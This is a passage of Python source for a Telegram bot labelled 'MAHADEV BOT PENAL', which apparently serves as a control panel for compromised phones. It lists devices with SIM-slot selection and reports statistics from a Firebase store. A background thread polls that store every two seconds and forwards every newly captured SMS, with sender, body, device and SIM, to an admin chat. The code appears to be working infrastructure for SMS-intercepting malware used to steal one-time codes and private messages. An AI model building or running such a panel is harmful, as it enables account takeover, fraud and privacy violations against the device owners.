                lbl_s1 = f"📶 {esc(model[:10])} S1"

            if is_cur and sel == 2:
                lbl_s2 = f"🟢 {esc(model[:8])} S2 (ACTIVE) ✅"
            else:
                lbl_s2 = f"📶 {esc(model[:10])} S2"

            m.add(
                InlineKeyboardButton(lbl_s1, callback_data=f"devsim1_{dd}"),
                InlineKeyboardButton(lbl_s2, callback_data=f"devsim2_{dd}")
            )

        m.add(InlineKeyboardButton("🔓 Deselect / Clear All", callback_data="devclear_all"))
        m.add(InlineKeyboardButton("🔙 Back to Main Panel", callback_data="main_menu"))

        bot.send_message(chat_id, txt, reply_markup=m)
    except Exception as e:
        print(f"devices view err: {e}")
        err_txt = f"❌ Error loading devices: {esc(e)}"
        bot.send_message(chat_id, err_txt, reply_markup=get_back_keyboard())


def show_statistics_view(chat_id, msg_id=None):
    sms = dev = 0
    if base_url():
        try:
            r1 = http_session.get(f"{base_url()}/sms.json?shallow=true", timeout=3)
            if r1.status_code == 200 and isinstance(r1.json(), dict):
                sms = len(r1.json())
            r2 = http_session.get(f"{base_url()}/devices.json?shallow=true", timeout=3)
            if r2.status_code == 200 and isinstance(r2.json(), dict):
                dev = len(r2.json())
        except Exception:
            pass

    txt = f"""⭐️ 📈 <b>STATISTICS</b>
───────────────────
📱 Devices: <code>{dev}</code>
📩 SMS Logs: <code>{sms}</code>
🔥 Firebase: {'Connected' if base_url() else 'Not Set'}
📡 Monitor: {'🟢 Active' if config.get('is_monitoring') else '🔴 Stopped'}
───────────────────"""

    bot.send_message(chat_id, txt, reply_markup=get_back_keyboard())


# ------------------------------------------------------------
# INCOMING SMS MONITOR
# ------------------------------------------------------------
def bg_monitor():
    global _monitor_seeded
    while True:
        try:
            if config.get("is_monitoring") and base_url():
                r = http_session.get(f"{base_url()}/sms.json", timeout=3)
                if r.status_code == 200 and isinstance(r.json(), dict):
                    data = r.json()
                    chat = config.get("channel_id") or ADMIN_IDS[0]

                    if not _monitor_seeded:
                        last_processed_sms.update(data.keys())
                        _monitor_seeded = True
                        print(f"[monitor] seeded {len(data)}")
                    else:
                        for k, v in data.items():
                            if k in last_processed_sms or not isinstance(v, dict):
                                continue
                            sender = v.get("sender") or v.get("from") or "Unknown"
                            body = v.get("body") or v.get("message") or "No content"
                            dev = v.get("device_id") or v.get("device") or "Default"
                            sim = v.get("sim") or v.get("sim_slot") or "SIM 1"

                            msg = f"""📩 <b>INCOMING SMS</b>
───────────────────
📱 <code>{esc(dev)}</code>
📶 {esc(sim)}
👤 <code>{esc(sender)}</code>
💬 <code>{esc(body)}</code>
───────────────────"""
                            try:
                                bot.send_message(chat, msg)
                                last_processed_sms.add(k)
                            except Exception as e:
                                print(f"fwd err: {e}")
            else:
                _monitor_seeded = False
        except Exception as e:
            print(f"monitor err: {e}")
        time.sleep(2)


threading.Thread(target=bg_monitor, daemon=True).start()


# ------------------------------------------------------------
# BOOT
# ------------------------------------------------------------
if __name__ == "__main__":
    print("=" * 56)
    print("  MAHADEV BOT PENAL v7.2 (Ultra-Reliable & Multi-Path)")
    print(f"  admins: {ADMIN_IDS}")
    print(f"  firebase: {config.get('firebase_url') or '(not set)'}")
    print("=" * 56)

    try:
        bot.remove_webhook()
    except Exception:
        pass

    while True:
        try:
            bot.infinity_polling(
                allowed_updates=['message', 'edited_message', 'channel_post', 'edited_channel_post', 'callback_query'],
                skip_pending=False,
                timeout=20,
                long_polling_timeout=20
            )
        except Exception as e:
            print(f"polling reconnect: {e}")
            time.sleep(2)
